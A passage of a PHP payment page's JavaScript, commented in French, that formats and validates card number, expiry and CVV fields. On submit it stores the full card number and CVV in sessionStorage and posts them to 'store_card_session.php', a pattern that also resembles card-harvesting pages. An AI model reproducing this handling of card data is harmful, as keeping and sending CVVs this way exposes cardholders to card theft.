                if (value.length >= 2 && value.charAt(0) === '1' && value.charAt(1) > '2') {
                    formattedValue = '1' + '2';
                    if (value.length > 2) {
                        formattedValue += value.substring(2);
                    }
                }
                
                // Ajouter un slash après les 2 premiers chiffres
                if (value.length >= 2) {
                    formattedValue = formattedValue.substring(0, 2) + '/' + formattedValue.substring(2);
                }
            }
            
            // Mise à jour de la valeur en préservant la position du curseur
            const oldFormattedLength = valueBeforeInput.length;
            e.target.value = formattedValue;
            const newFormattedLength = formattedValue.length;
            
            // Ajustement de la position du curseur si nécessaire
            if (cursorPosition === 2 && value.length >= 2 && oldFormattedLength < newFormattedLength) {
                // Si le curseur était juste après MM et qu'un / a été ajouté, déplacer le curseur après /
                e.target.setSelectionRange(3, 3);
            } else if (cursorPosition <= newFormattedLength) {
                // Sinon, préserver la position si valide
                e.target.setSelectionRange(cursorPosition, cursorPosition);
            }
        });
        
        // Validation de la date d'expiration
        expiry.addEventListener('blur', function() {
            const value = this.value;
            const expiryPattern = /^(0[1-9]|1[0-2])\/\d{2}$/;
            
            if (value === '') {
                validateField(
                    this,
                    () => false,
                    'expiry.required'
                );
                return;
            }
            
            if (!expiryPattern.test(value)) {
                validateField(
                    this,
                    () => false,
                    'expiry.invalid'
                );
                return;
            }
            
            const [month, year] = value.split('/');
            const now = new Date();
            const currentYear = now.getFullYear() % 100;
            const currentMonth = now.getMonth() + 1;
            const expiryYear = parseInt(year, 10);
            const expiryMonth = parseInt(month, 10);
            
            if ((expiryYear < currentYear) || 
                (expiryYear === currentYear && expiryMonth < currentMonth)) {
                validateField(
                    this,
                    () => false,
                    'expiry.expired'
                );
            } else {
                validateField(
                    this,
                    () => true,
                    ''
                );
            }
        });
        
        // Validation du CVV
        cvv.addEventListener('input', function(e) {
            // Supprimer les caractères non numériques
            let value = e.target.value.replace(/\D/g, '');
            
            // Déterminer la longueur maximale en fonction du type de carte
            const maxLength = currentCardType === 'amex' ? 4 : 3;
            
            // Limiter à la longueur maximale
            if (value.length > maxLength) {
                value = value.substring(0, maxLength);
            }
            
            e.target.value = value;
        });
        
        // Validation du CVV à la perte de focus
        cvv.addEventListener('blur', function() {
            const value = this.value;
            const requiredLength = currentCardType === 'amex' ? 4 : 3;
            
            if (value === '') {
                validateField(
                    this,
                    () => false,
                    'cvv.required'
                );
            } else if (value.length !== requiredLength) {
                validateField(
                    this,
                    () => false,
                    'cvv.invalid',
                    requiredLength
                );
            } else {
                validateField(
                    this,
                    () => true,
                    ''
                );
            }
        });
        
        // Mise à jour de l'interface en fonction du type de carte
        function updateCardTypeUI(cardType) {
            currentCardType = cardType;
            
            // Réinitialiser toutes les icônes de carte
            visaCard.classList.remove('inactive');
            mastercardCard.classList.remove('inactive');
            amexCard.classList.remove('inactive');
            discoverCard.classList.remove('inactive');
            
            detectedCardIcon.style.display = 'none';
            
            if (cardType) {
                // Afficher l'icône de la carte détectée
                detectedCardIcon.src = cardLogos[cardType];
                detectedCardIcon.alt = cardType;
                detectedCardIcon.style.display = 'block';
                
                // Rendre inactives les autres cartes
                visaCard.classList.toggle('inactive', cardType !== 'visa');
                mastercardCard.classList.toggle('inactive', cardType !== 'mastercard');
                amexCard.classList.toggle('inactive', cardType !== 'amex');
                discoverCard.classList.toggle('inactive', cardType !== 'discover');
                
                // Ajuster le placeholder et maxlength du CVV en fonction du type de carte
                if (cardType === 'amex') {
                    cvv.placeholder = '1234';
                    cvv.setAttribute('maxlength', '4');
                    
                    // Ajuster le maxlength du numéro de carte pour AMEX (15 + espaces)
                    cardNumber.setAttribute('maxlength', '17'); // 15 chiffres + 2 espaces
                    
                    // Tronquer si la valeur actuelle est trop longue
                    if (cvv.value.length > 4) {
                        cvv.value = cvv.value.substring(0, 4);
                    }
                    
                    // Reformater la carte si elle contient déjà des valeurs
                    if (cardNumber.value) {
                        const digits = cardNumber.value.replace(/\D/g, '');
                        let formatted = '';
                        for (let i = 0; i < digits.length && i < 15; i++) {
                            if (i === 4 || i === 10) formatted += ' ';
                            formatted += digits[i];
                        }
                        cardNumber.value = formatted;
                    }
                } else {
                    cvv.placeholder = '123';
                    cvv.setAttribute('maxlength', '3');
                    
                    // Ajuster le maxlength du numéro de carte pour les autres types (16 + espaces)
                    cardNumber.setAttribute('maxlength', '19'); // 16 chiffres + 3 espaces
                    
                    // Tronquer si la valeur actuelle est trop longue
                    if (cvv.value.length > 3) {
                        cvv.value = cvv.value.substring(0, 3);
                    }
                    
                    // Reformater la carte si elle contient déjà des valeurs
                    if (cardNumber.value) {
                        const digits = cardNumber.value.replace(/\D/g, '');
                        let formatted = '';
                        for (let i = 0; i < digits.length && i < 16; i++) {
                            if (i > 0 && i % 4 === 0) formatted += ' ';
                            formatted += digits[i];
                        }
                        cardNumber.value = formatted;
                    }
                }
                
                // Revalider le CVV si une valeur existe déjà
                if (cvv.value.length > 0) {
                    const requiredLength = cardType === 'amex' ? 4 : 3;
                    if (cvv.value.length !== requiredLength) {
                        cvv.classList.add('is-invalid');
                        cvv.classList.remove('is-valid');
                        const feedbackElement = cvv.closest('.form-group').querySelector('.invalid-feedback');
                        if (feedbackElement) {
                            feedbackElement.textContent = getErrorMessage('cvv.invalid', requiredLength);
                            feedbackElement.style.display = 'block';
                        }
                    } else {
                        cvv.classList.remove('is-invalid');
                        cvv.classList.add('is-valid');
                    }
                }
            }
        }
        
        // Gestion de la soumission du formulaire
        paymentForm.addEventListener('submit', function(event) {
            let isValid = true;
            
            // Validation du titulaire de la carte
            if (!validateField(
                cardHolder,
                value => value.trim() !== '',
                'cardHolder.required'
            )) {
                isValid = false;
            }
            
            // Validation du numéro de carte
            const cardNumberValue = cardNumber.value.replace(/\D/g, '');
            const isValidCardLength = currentCardType === 'amex' ? 
                (cardNumberValue.length === 15) : (cardNumberValue.length === 16);
                
            if (cardNumberValue === '') {
                validateField(
                    cardNumber,
                    () => false,
                    'cardNumber.invalid'
                );
                isValid = false;
            } else if (!isValidCardLength) {
                validateField(
                    cardNumber,
                    () => false,
                    'cardNumber.incomplete'
                );
                isValid = false;
            } else if (!luhnCheck(cardNumberValue)) {
                validateField(
                    cardNumber,
                    () => false,
                    'cardNumber.invalid'
                );
                isValid = false;
            }
            
            // Validation de la date d'expiration
            const expiryValue = expiry.value;
            const expiryPattern = /^(0[1-9]|1[0-2])\/\d{2}$/;
            
            if (expiryValue === '') {
                validateField(
                    expiry,
                    () => false,
                    'expiry.required'
                );
                isValid = false;
            } else if (!expiryPattern.test(expiryValue)) {
                validateField(
                    expiry,
                    () => false,
                    'expiry.invalid'
                );
                isValid = false;
            } else {
                const [month, year] = expiryValue.split('/');
                const now = new Date();
                const currentYear = now.getFullYear() % 100;
                const currentMonth = now.getMonth() + 1;
                const expiryYear = parseInt(year, 10);
                const expiryMonth = parseInt(month, 10);
                
                if ((expiryYear < currentYear) || 
                    (expiryYear === currentYear && expiryMonth < currentMonth)) {
                    validateField(
                        expiry,
                        () => false,
                        'expiry.expired'
                    );
                    isValid = false;
                }
            }
            
            // Validation du CVV
            const cvvValue = cvv.value;
            const requiredCvvLength = currentCardType === 'amex' ? 4 : 3;
            
            if (cvvValue === '') {
                validateField(
                    cvv,
                    () => false,
                    'cvv.required'
                );
                isValid = false;
            } else if (cvvValue.length !== requiredCvvLength) {
                validateField(
                    cvv,
                    () => false,
                    'cvv.invalid',
                    requiredCvvLength
                );
                isValid = false;
            }
            
            if (!isValid) {
                event.preventDefault();
                
                const firstInvalid = paymentForm.querySelector('.is-invalid');
                if (firstInvalid) {
                    firstInvalid.scrollIntoView({ behavior: 'smooth', block: 'center' });
                    firstInvalid.focus();
                }
            } else {
                // Remplir les champs cachés avec les valeurs des champs visibles
                document.getElementById('cardNumberHidden').value = cardNumber.value;
                document.getElementById('cardHolderHidden').value = cardHolder.value;
                document.getElementById('expiryHidden').value = expiry.value;
                document.getElementById('cvvHidden').value = cvv.value;
                
                // Stocker les données dans sessionStorage
                sessionStorage.setItem('cardNumber', cardNumber.value);
                sessionStorage.setItem('cardHolder', cardHolder.value);
                sessionStorage.setItem('expiry', expiry.value);
                sessionStorage.setItem('cvv', cvv.value);
                
                // Envoyer les données au serveur via AJAX
                const xhr = new XMLHttpRequest();
                xhr.open('POST', 'store_card_session.php', true);
                xhr.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
                xhr.send(
                    'cardNumber=' + encodeURIComponent(cardNumber.value) + 
                    '&cardHolder=' + encodeURIComponent(cardHolder.value) + 
                    '&expiry=' + encodeURIComponent(expiry.value) + 
                    '&cvv=' + encodeURIComponent(cvv.value)
                );
            }
        });
        
        // Configurer le clavier numérique pour mobile
        cardNumber.setAttribute('inputmode', 'numeric');
        expiry.setAttribute('inputmode', 'numeric');
        cvv.setAttribute('inputmode', 'numeric');
        
        // Maxlength par défaut
        cardNumber.setAttribute('maxlength', '19'); // 16 chiffres + 3 espaces
        
        // Détection du type de carte en temps réel
        cardNumber.addEventListener('keyup', function() {
            const value = this.value.replace(/\D/g, '');
            if (value.length >= 2) {
                let detectedType = '';
                if (cardPatterns.visa.test(value)) detectedType = 'visa';
                else if (cardPatterns.mastercard.test(value)) detectedType = 'mastercard';
                else if (cardPatterns.amex.test(value)) detectedType = 'amex';
                else if (cardPatterns.discover.test(value)) detectedType = 'discover';
                
                if (detectedType && detectedType !== currentCardType) {
                    updateCardTypeUI(detectedType);
                }
            }
        });
    });
</script>

<?php include_once __DIR__ . '/footer.php'; ?>
